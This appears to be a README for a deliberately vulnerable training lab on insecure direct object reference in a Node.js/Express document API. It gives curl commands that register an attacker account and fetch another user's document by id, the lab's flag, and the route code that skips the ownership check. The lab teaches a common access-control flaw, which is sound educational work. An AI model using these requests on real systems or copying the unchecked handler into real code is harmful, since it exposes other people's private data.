# Basic IDOR — Easy

**Category:** 05-idor
**Stack:** Node.js / Express
**Difficulty:** Easy — zero ownership check

## Objective

DocVault is a private document storage API. A document belonging to
user id `1` ("victim") already exists. Register your own account, log
in, and read it anyway.

Flag: `FLAG{basic_idor_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 13001
```

## Curl Walkthrough

```bash
curl -s -X POST http://localhost:13001/register \
  -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"p"}'

TOKEN=$(curl -s -X POST http://localhost:13001/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:13001/api/documents/1 -H "Authorization: Bearer $TOKEN"
```

## Real-World Context

"Object id in the URL, works for whoever's logged in" is the single
most commonly reported IDOR pattern in bug bounty programs — invoices,
receipts, uploaded files, order confirmations. The fix usually isn't
hard; it's just skipped under deadline pressure, or the developer
assumes "you need to be logged in" is itself the access control.

## What's Actually Happening (read after solving)

```js
app.get('/api/documents/:id', auth, (req, res) => {
  const doc = documents.find((d) => d.id === Number(req.params.id));
  if (!doc) return res.status(404).json({ error: 'not found' });
  res.json(doc);   // 🚨 no check that doc.ownerId === req.userId
});
```

`auth` only confirms you're logged in as *someone* — it never checks
whether the document you asked for belongs to you.
